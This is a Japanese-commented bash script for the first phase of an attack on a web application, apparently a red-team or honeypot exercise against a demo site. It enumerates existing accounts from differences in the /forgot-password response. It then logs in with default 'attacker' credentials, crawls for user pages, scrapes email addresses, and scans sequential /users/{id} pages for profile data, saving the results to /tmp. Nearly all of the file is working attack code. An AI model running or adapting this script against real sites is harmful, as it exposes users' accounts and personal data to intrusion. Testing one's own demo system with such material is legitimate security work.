#!/bin/bash
# フェーズ1: ユーザー列挙
# Step1: /forgot-password のレスポンス差分でメールアドレスの存在を未認証で確認（ユーザー列挙脆弱性）
#         存在する → "パスワードリセットリンクをメールで送信しました。"
#         存在しない → "そのメールアドレスのアカウントは見つかりませんでした。"
# Step2〜: ログイン後クロール＋連番スキャンでユーザー詳細を収集

source "$(dirname "$0")/common.sh"

log "=== ユーザー列挙 ==="

# Step1: パスワードリセットフォームでメールアドレスの存在確認（未認証・ユーザー列挙脆弱性）
log "Step1: /forgot-password のレスポンス差分でメールアドレスを列挙（未認証）..."
CANDIDATE_EMAILS=(
    "hanako.tanaka@email.demo.nrkk.technology"
    "jiro.suzuki@email.demo.nrkk.technology"
    "taro.kanrisha@email.demo.nrkk.technology"
    "nobody@email.demo.nrkk.technology"
    "admin@email.demo.nrkk.technology"
    "test@example.com"
)
FOUND_EMAILS=()
RESET_CSRF=$(curl -s -c "$COOKIE_JAR" -b "$COOKIE_JAR" "$BASE_URL/forgot-password" \
    | grep -oP 'name="_token" value="\K[^"]+' | head -1)

for email in "${CANDIDATE_EMAILS[@]}"; do
    BODY=$(curl -s -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
        -d "email=${email}&_token=${RESET_CSRF}" \
        "$BASE_URL/forgot-password")
    if echo "$BODY" | grep -q "送信しました"; then
        ok "存在するアカウント: $email"
        FOUND_EMAILS+=("$email")
    elif echo "$BODY" | grep -q "見つかりませんでした"; then
        warn "存在しないアカウント: $email"
    else
        warn "不明なレスポンス: $email"
    fi
    # CSRFトークンは1リクエストごとに再取得
    RESET_CSRF=$(curl -s -c "$COOKIE_JAR" -b "$COOKIE_JAR" "$BASE_URL/forgot-password" \
        | grep -oP 'name="_token" value="\K[^"]+' | head -1)
    sleep 0.3
done
ok "列挙完了: ${#FOUND_EMAILS[@]} 件のアカウントを発見"
printf '%s\n' "${FOUND_EMAILS[@]}" > /tmp/found_emails.txt
sleep_delay

# Step2: ログインして認証済みクロールでユーザーURLを発見
CREDS="${ATTACKER_CREDS:-hanako.tanaka@email.demo.nrkk.technology:password}"
EMAIL=$(echo "$CREDS" | cut -d: -f1)
PASS=$(echo "$CREDS" | cut -d: -f2-)
log "Step2: ログインしてサイトをクロール..."
STATUS=$(login "$EMAIL" "$PASS")
ok "ログイン: HTTP $STATUS"
sleep_delay

crawl_site

# クロール結果からユーザー関連URLを発見
log "Step3: クロール結果からユーザー関連URLを抽出..."
USER_PATHS=$(find_urls_matching "/users")
if [ -n "$USER_PATHS" ]; then
    ok "ユーザー関連URL発見:"
    echo "$USER_PATHS"
fi
sleep_delay

# Step4: ユーザー一覧が存在すればメールアドレスを収集
for path in $(echo "$USER_PATHS" | grep -E '^/users$'); do
    log "ユーザー一覧を取得: $path"
    BODY=$(get "$path")
    EMAILS=$(echo "$BODY" | grep -oP '[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}' | sort -u)
    if [ -n "$EMAILS" ]; then
        ok "発見したメールアドレス:"
        echo "$EMAILS"
        echo "$EMAILS" > /tmp/found_emails.txt
    fi
done
sleep_delay

# Step5: IDを連番で総当たり（クロールで発見したユーザー系パスを元に）
log "Step4: ID連番スキャン（/users/{id} パターン）..."
FOUND_USERS=()
for i in $(seq 1 20); do
    CODE=$(curl -s -o /dev/null -w "%{http_code}" \
        -c "$COOKIE_JAR" -b "$COOKIE_JAR" "$BASE_URL/users/$i")
    if [ "$CODE" = "200" ]; then
        BODY=$(get "/users/$i")
        NAME=$(echo "$BODY" | grep -oP '<h[123][^>]*>\K[^<]+' | head -1 | xargs)
        EMAIL_FOUND=$(echo "$BODY" | grep -oP '[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}' | head -1)
        ok "ユーザー発見: id=$i name='$NAME' email='$EMAIL_FOUND'"
        FOUND_USERS+=("$i:$EMAIL_FOUND")
        if echo "$EMAIL_FOUND" | grep -qi "admin@example\.com"; then
            warn "!!! ハニートークン発見: admin@example.com (id=$i) !!!"
        fi
    fi
    sleep 0.2
done

log "列挙完了: ${#FOUND_USERS[@]} ユーザー発見"
printf '%s\n' "${FOUND_USERS[@]}" > /tmp/found_users.txt
ok "ユーザー情報を /tmp/found_users.txt に保存"
